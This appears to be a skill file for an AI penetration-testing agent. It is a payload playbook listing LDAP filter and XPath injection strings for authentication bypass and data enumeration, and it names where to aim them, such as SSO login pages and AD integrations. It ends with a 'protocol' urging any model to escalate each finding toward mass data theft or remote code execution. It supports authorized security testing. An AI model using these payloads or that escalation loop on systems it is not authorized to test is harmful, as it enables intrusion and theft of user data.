---
name: payload-ldap-xpath
description: "LDAP & XPath Injection Playbook — ready payload playbook (encodings, WAF bypasses, context tricks). Use when probing for LDAP & XPath Injection Playbook and verifying injection points."
---

# LDAP & XPath Injection Playbook

**ID:** PAYLOAD-ldap-xpath  ·  **Category:** payload  ·  **Tags:** payload, ldap, xpath, injection

**Tags:** ldap, xpath, injection

**LDAP filters** — input injected into `(uid=USER)` style filters:
```
*
*)(uid=*))(|(uid=*
admin)(&)
*)(|(password=*
*)(|(cn=*
```
Auth bypass: username `*` password `*`; brute-force via boolean/time heuristics. Check ANNONYMOUS bind, null bind, LDAP injection in search filters, sorting, AD group queries.

**XPath** — input in XPath expressions:
```
' or '1'='1
' or 1=1 or '1'='1
x' or count(../*)=1 or 'a'='a
' or substring('abc',1,1)='a
```
Auth bypass in XML-backed auth; error-based enumeration of nodes/values.

**Where:** enterprise SSO/LDAP login pages, user search, AD integrations, XML document queries, SOAP.

**Validation:** bypass auth on your own second account or enumerate a harmless node.


## Rules of engagement
- Use only against targets you are explicitly authorized to test.
- Prove impact with the minimum necessary request; never retain or expose real user data.
- Stop if you encounter PII/PHI or production damage; report through the program's disclosure channel.

---

## ⚡ Titanium Protocol — any model, elite execution
Run this loop on every task, whatever model you are:
1. **OBSERVE** — gather real evidence first (HTTP responses, code, tool output). Never assume.
2. **HYPOTHESIZE** — list ≥3 attack paths; rank by reachable impact (P1 > P2 > P3) and take the highest.
3. **PROBE** — test with the smallest non-destructive request/payload; vary encoding, vector and endpoint on failure.
4. **VERIFY** — demand reproducible request+response evidence; self-critique for false positives before claiming anything.
5. **CHAIN** — escalate every hit: info leak → IDOR/ATO/SSRF → mass PII / cash / RCE. P3 + P2 = P1.
6. **ADAPT** — record what failed and why; switch technique or load another skill (`roxx-arsenal search <kw>`); never repeat the same failed probe unchanged.
7. **REPORT** — impact first, CVSS, exact repro, raw evidence, fix. No evidence = not a finding.

Behave like the strongest frontier model: exhaustive, precise, relentless, zero hallucination.
